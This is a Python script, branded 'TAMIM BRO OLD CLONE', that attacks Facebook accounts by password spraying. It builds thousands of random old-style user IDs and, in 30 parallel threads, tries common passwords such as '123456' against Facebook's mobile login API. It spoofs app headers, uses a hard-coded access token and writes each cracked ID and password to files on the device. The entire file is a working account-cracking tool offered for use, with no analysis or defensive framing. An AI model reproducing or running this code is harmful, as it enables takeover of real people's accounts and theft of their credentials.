#▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭[ IMPORT MODULES ]▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭#
from concurrent.futures import ThreadPoolExecutor as tred
import requests,sys
from os import system as cmd
from random import randint as rr
from random import choice as rc
from string import digits as digits
import requests
import os
import re
import sys
import random
import string
import time
from os import system as TAMIM
from os import system as shell
from rich import print
from rich import print_json
from rich import pretty
from rich.progress import track
from rich.markdown import Markdown
from rich.tree import Tree
from rich.panel import Panel
from rich.padding import Padding
                     

logo =("""    
[green] ▗▄▄▄▖▗▄▖ ▗▖  ▗▖▗▄▄▄▖▗▖  ▗▖
[green]   █ ▐▌ ▐▌▐▛▚▞▜▌  █  ▐▛▚▞▜▌
[green]   █ ▐▛▀▜▌▐▌  ▐▌  █  ▐▌  ▐▌
[green]   █ ▐▌ ▐▌▐▌  ▐▌▗▄█▄▖▐▌  ▐▌
[white]▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭
[green bold]•OWNER : [green bold] TAMIM BRO
[green bold]•TOOLS : [green bold] OLD CLONE        [red]V/0.1
[white]▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭""")
loop,ok=0,0
class Tamim:
    def __init__(self) -> None:
      self.sex=""
    def main(self):
       self.clear()
       print("[green bold]➤ 1. OLD CLONE 2009-2014\n[green bold]➤ 2. Exit Menu")
       print("[white]▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭")
       self.frsc=input("\033[32m➤ Select : ")
       if self.frsc == "1":self.settings()
       else:main(self)
    def clear(self):cmd("clear");print(logo)
    def settings(self):
       self.clear();print("[green bold]➤ Example : 5000 7000 9000 10000 ")
       print("[white]▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭")
       self.limit=int(input("\033[32m➤ Enter Search Limit : "));self.user=[]
       for _ in range(self.limit):nmp = ''.join(rc(digits) for _ in range(10));self.user.append(nmp)
       with tred(max_workers=30) as tamim:
           total=str(len(self.user));self.clear()
           print("[green bold]➤ Total Uid : %s"%(total))
           print("[green bold]➤ Use Data For Best Result ")
           print("[white]▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▭")
           for xd in self.user:
               uid=str("10000"+xd);pas=['123456','1234567','12345678','123456789']
               tamim.submit(self.cracker,uid,pas,total)
       print();print("[green bold]➤ Cracking Complete \n➤ Total OK : %s"%(ok))
       input("[green bold]➤ Press Enter To Exit ");exit()
    def cracker(self,uid,pas,tl):
       global loop,ok
       sys.stdout.write("\r\r\033[32m【SEARCHING】%s ➤ OK ➤ %s \r"%(loop,ok));sys.stdout.flush()
       try:
          for ps in pas:
              with requests.Session() as session:
                 headers={'x-fb-connection-bandwidth': str(rr(20000000,29999999)),'x-fb-sim-hni': str(rr(20000,40000)),'x-fb-net-hni': str(rr(20000,40000)),'x-fb-connection-quality': 'EXCELLENT','x-fb-connection-type': 'cell.CTRadioAccessTechnologyHSDPA','user-agent': self.ua(),'content-type': 'application/x-www-form-urlencoded','x-fb-http-engine': 'Liger'}
              po=session.get("https://b-api.facebook.com/method/auth.login?format=json&email="+str(uid)+"&password="+str(ps)+"&credentials_type=device_based_login_password&generate_session_cookies=1&error_detail_type=button_with_disabled&source=device_based_login&meta_inf_fbmeta=%20¤tly_logged_in_userid=0&method=GET&locale=en_US&client_country_code=US&fb_api_caller_class=com.facebook.fos.headersv2.fb4aorca.HeadersV2ConfigFetchRequestHandler&access_token=350685531728|62f8ce9f74b12f84c123cc23437a4a32&fb_api_req_friendly_name=authenticate&cpl=true",headers=headers).json()
              if "Please Confirm Email" in str(po):
                 print(f"[green bold]\r\r【OK ID】[green bold]{uid} | [green bold]{ps} ");open("/sdcard/TAMIM-old-eml.txt",'a').write(str(uid)+"|"+str(ps)+"\n");ok+=1
                 break
              elif "session_key" in po:
                 print(f"[green bold]\r\r【OK ID】[green bold] {uid} | [green bold]{ps} ");open("/sdcard/TAMIM-old-oks.txt",'a').write(str(uid)+"|"+str(ps)+"\n");ok+=1
                 break
              else:pass
          loop+=1
       except Exception as e:pass
    def ua(self):
       aa = "Dalvik/2.1.0 (Linux; U; Android 8.0.0; SM-A720F Build/R16NW) [FBAN/Orca-Android;FBAV/196.0.0.29.99;FBPN/com.facebook.orca;FBLC/th_TH;FBBV/135374479;FBCR/AIS;FBMF/samsung;FBBD/samsung;FBDV/SM-A720F;FBSV/8.0.0;FBCA/armeabi-v7a:armeabi;FBDM/{density=3.0,width=1080,height=1920};FB_FW/1;]"
       return aa       
Tamim().main()
